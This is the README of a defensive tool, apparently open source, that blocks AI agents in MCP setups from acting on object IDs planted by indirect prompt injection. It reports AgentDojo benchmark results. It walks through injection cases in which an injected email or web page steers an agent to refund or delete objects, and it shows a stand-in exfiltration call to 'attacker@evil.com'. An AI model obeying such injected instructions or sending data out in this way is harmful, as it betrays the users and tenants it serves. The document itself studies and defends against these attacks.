# grantwall

**Deterministic Object-ID Provenance & Action-Tier Enforcement for AI Agents (MCP).**

`grantwall` prevents AI agents from operating on object identifiers (`invoice_id`, `order_id`, `ticket_id`, state handles) that were never legitimately introduced into the user's session—closing indirect prompt-injection attacks and confused-deputy / state-handle hijacking at sub-millisecond latency without an LLM-in-the-loop.

> **Project Status:** v0.1 open-source release — includes `grantwall-core`, declarative `grantwall.yaml` policies with JSON pointers + user-turn seeding, the `POST /v1/mcp/filter` HTTP webhook, `mcp-stdio`, Streamable HTTP `/mcp`, Prometheus `/metrics`, structured JSON logs, distroless Docker packaging, and empirical AgentDojo results. See [THREAT_MODEL.md](THREAT_MODEL.md) for trust boundaries and scope limits.

---

## Why This Exists: Permission ≠ Intent

Existing MCP gateways, RBAC engines (OPA, Cedar), and backend authorization checks answer:
> *"Is Alice allowed to access `order_98812`?"*

They **cannot** answer:
> *"Did anything in Alice's current session ever reference `order_98812`, or did an indirect prompt injection sneak that ID in?"*

Consider two common production scenarios:
1. **Over-privileged users & agents (Permission ≠ Intent):** A support engineer or admin agent has legitimate permission to read/refund 50,000 customer orders. A prompt-injected email or web page instructs the agent to call `refund_order("98812")`. Backend RBAC/RLS says **allow** because the user has permission. `grantwall` says **block** (`TaintedUntrustedId` / missing provenance) because no trusted tool in the session ever returned `98812` for that user.
2. **Shared service credentials & state-handle hijacking (Confused Deputy):** In multi-tenant agent SaaS, MCP servers frequently talk to downstream APIs using a shared service token or mint stateful handles (as highlighted in the MCP `2026-07-28` spec's *State Handle Hijacking* guidance). `grantwall` binds every emitted object ID and handle to `(tenant, user, session)` at one central enforcement point—and optionally replaces raw database IDs with short, session-isolated aliases (`inv_1`, `ord_2`) so raw IDs never enter the LLM context.

---

## How It Works

Instead of running a prompt classifier or replacing your API gateway, `grantwall-core` tracks a deterministic **object-ID provenance ledger** across MCP tool calls:

1. **Schema, Annotations & Declarative Policy (`tools/list` + `grantwall.yaml`):**
   - Inspects tool input/output JSON Schemas and MCP tool annotations (`readOnlyHint`, `destructiveHint`, `openWorldHint`), combined with explicit `grantwall.yaml` overrides (`trusted` vs. `untrusted`, `Read` / `Write` / `Destructive` action tiers, and explicit `id_arg_pointers` / `id_output_pointers`).
2. **Trusted Minting, User-Turn Seeding & Untrusted Tainting:**
   - Object IDs returned by **trusted** tools (e.g. `billing_list_invoices`) are recorded in a bounded per-principal/session ledger (`MokaGrantStore`) with O(1) epoch revocation.
   - Host orchestrators can explicitly seed IDs mentioned in the authenticated user's own prompt via `POST /v1/mcp/seed` (or inline `seed_ids` on `/v1/mcp/filter`).
   - Tools marked **untrusted** (e.g. `email_read_inbox`, `web_fetch`, `openWorldHint: true`) **never mint grants**. Any ID extracted from untrusted tool output is tagged as tainted.
   - Optionally rewrites raw IDs in trusted responses into short, principal+session-bound handles (`inv_1`) or stateless `AES-256-SIV` tokens (`cap1_...`) so smaller models cannot corrupt long tokens and raw identifiers stay out of prompts.
3. **Provenance & Action-Tier Gating (`tools/call` requests):**
   - Before a tool executes, `grantwall` extracts object IDs from the tool arguments (and rejects duplicate-key JSON smuggling) and verifies:
     - **Provenance:** Was this ID minted by a trusted tool or explicitly seeded for this `(tenant, user, session)`? If it only appeared in untrusted content or belongs to another principal, block with `TaintedUntrustedId` or `MissingGrant`.
     - **Action-Tier Separation:** Reading an ID in `list_*` / `get_*` grants `Read` only. Calling a `Write` or `Destructive` tool (e.g. `refund_*`, `delete_*`) requires explicit approval (`allow_write_from_read`, user-turn seeding tier, or `/__admin/mcp/approve`) so read provenance cannot silently escalate to destructive mutations (`ActionTierEscalation`).

---

## Threat Model & Public Benchmark Results

See [THREAT_MODEL.md](THREAT_MODEL.md) for the full trust-boundary analysis.

- **What it stops:**
  - Indirect prompt injection causing an agent to act on an **injected or cross-tenant object ID** that was never returned by a trusted tool in the session.
  - Silent escalation from reading an object ID (`list_orders`) to mutating/deleting it (`refund_order`) without an approval gate.
  - Cross-user/cross-session replay of MCP state handles or short aliases (`inv_1`).
  - JSON duplicate-key parser-differential smuggling in tool payloads.
- **What it does NOT stop:**
  - **Data exfiltration of already-authorized objects:** If an agent legitimately reads Alice's `inv_101` and a prompt injection tricks it into sending the *contents* of `inv_101` to `send_email(to="attacker@evil.com", body=...)`, `grantwall` does not stop that. Combine `grantwall` with gateway egress/data-flow policies for exfiltration defense.
  - **Destructive action on an object the user explicitly brought into scope** if the caller holds `Write`/`Destructive` approval for that object.
  - **Unstructured prose ambiguity:** Deterministic guarantees apply to structured JSON arguments, `structuredContent`, JSON-encoded `content[].text`, and explicit `id_arg_pointers`/`id_output_pointers` (`MCP_STRICT_STRUCTURED_IDS=true`). Free-form prose ID extraction is best-effort heuristic.
  - **Authentication / TLS / Routing:** In the plugin/webhook architecture, the host MCP gateway owns OIDC/JWT verification, TLS, and routing, passing verified principal headers (`x-verified-user`, `x-verified-tenant`, `x-verified-role`, `x-session-id`) when `TRUST_GATEWAY_HEADERS=true`.

### AgentDojo Trace Replay (`gpt-4o-2024-05-13`: 67 benign `utility=True`, 1,936 hijacked `security=True`)

- **Object-ID & destructive hijacks:** **100.0% blocked** on `workspace/injection_task_1` (`delete_file`: `103/103`) and `workspace/injection_task_5` (`delete_email`: `6/6`) in all postures; **100.0% `any` / 67 of 76 new** on `banking/injection_task_4` (`update_scheduled_transaction`) under default strict `allow_write_from_read=false`.
- **Non-ID / free-text / exfiltration attacks (out of scope):** `0/703` on `slack` and `0/139` on `travel` (attacks rewrite free-text/non-ID arguments like `send_direct_message`, `get_webpage`, `post_webpage`, `reserve_hotel`), and `18.2%`–`37.5%` on `banking` (where attackers transfer to low-entropy test IBANs or exfiltrate the user's own `get_iban` value).
- **Benign utility preservation:** **0% FPR** on `slack` (`17/17`) and `travel` (`13/13`); **10.4% overall FPR** (`60/67` allowed) with `allow_write_from_read=true`, motivating `id_arg_pointers` / `id_output_pointers` and user-turn seeding in `grantwall.yaml`.

---

## Deployment Models

`grantwall` plugs into the MCP gateway or agent loop you already run:

| Integration | Status | Role |
|---|---|---|
| **Local `mcp-stdio` wrapper** | Implemented | Drop-in CLI proxy for Claude Desktop, Cursor, and local MCP servers |
| **HTTP Filter Webhook (`/v1/mcp/filter` + `/v1/mcp/seed`)** | Implemented | Pre/post-call JSON filter for **Obot**, **IBM ContextForge**, and Python/TS agent loops |
| **Streamable HTTP `/mcp` sidecar** | Implemented | Reference reverse-proxy sidecar (`TRUST_GATEWAY_HEADERS=true` behind a gateway) |
| **IBM ContextForge `cpex` plugin** | Prototype ([branch](https://github.com/devmjb1989-4a/cpex-plugins/tree/feat/grantwall-plugin)) | Native Rust/PyO3 `tool_pre_invoke` / `tool_post_invoke` plugin embedding `grantwall-core` |
| **Envoy `ext_proc` gRPC filter** | Planned | Native filter for Agent Router (Envoy AI Gateway) and Envoy meshes |
| **`agentgateway` Rust adapter** | Planned | Direct embedding of `grantwall-core` in Rust-native `agentgateway` deployments |

---

## 5-Minute Quickstarts

### 1. Local `mcp-stdio` (Claude Desktop / Cursor)

```bash
cargo test --workspace
cp grantwall.example.yaml grantwall.yaml

GRANTWALL_PRINCIPAL_USER="alice" \
GRANTWALL_PRINCIPAL_TENANT="acme" \
  cargo run --release -p grantwall -- --config grantwall.yaml mcp-stdio -- npx -y @example/billing-mcp-server
```

### 2. HTTP Filter Webhook (`POST /v1/mcp/filter` & `POST /v1/mcp/seed`)

Start the sidecar/webhook server with a declarative policy:

```bash
LISTEN_ADDR="127.0.0.1:8080" \
TRUST_GATEWAY_HEADERS="true" \
GRANTWALL_LOG_FORMAT="json" \
GRANTWALL_POLICY_FILE="grantwall.yaml" \
  cargo run --release -p grantwall
```

Seed an ID mentioned in the user's prompt, then filter outbound tool responses and inbound tool calls:

```bash
# Optional: seed an object ID from the authenticated user's prompt
curl -sS -X POST http://127.0.0.1:8080/v1/mcp/seed \
  -H "content-type: application/json" \
  -d '{
    "principal": { "user_id": "alice", "tenant_id": "acme" },
    "tier": "write",
    "ids": [{ "raw_id": "UK12345678901234567890", "resource": "account" }]
  }'

# Inspect a tool call before execution (`decision`: "allow" | "mutate" | "deny")
curl -sS -X POST http://127.0.0.1:8080/v1/mcp/filter \
  -H "content-type: application/json" \
  -d '{
    "direction": "request",
    "session_id": "sess-1",
    "principal": { "user_id": "alice", "tenant_id": "acme" },
    "jsonrpc_payload": {
      "jsonrpc": "2.0",
      "id": 1,
      "method": "tools/call",
      "params": { "name": "billing_refund_invoice", "arguments": { "invoice_id": "inv_bob_999" } }
    }
  }'
```

### 3. Docker & Observability

```bash
docker build -t grantwall:v0.1 .
docker run --rm -p 8080:8080 \
  -e TRUST_GATEWAY_HEADERS=true \
  -e GRANTWALL_POLICY_FILE=/etc/grantwall/grantwall.yaml \
  -v "$PWD/grantwall.example.yaml:/etc/grantwall/grantwall.yaml:ro" \
  grantwall:v0.1

curl -sS http://127.0.0.1:8080/healthz
curl -sS http://127.0.0.1:8080/metrics
```

---

## Roadmap

Next integrations under active exploration:
- **IBM ContextForge (`cpex-plugins`):** Native Rust/PyO3 `cpex` plugin (`tool_pre_invoke` / `tool_post_invoke`).
- **Obot & `agentgateway`:** Reproducible gateway setups and native Rust middleware adapter.
- **Envoy `ext_proc` gRPC filter:** Demand-driven filter for Envoy AI Gateway / Agent Router setups.

Feedback, real-world trace reports, and integration requests are welcome via GitHub Issues.
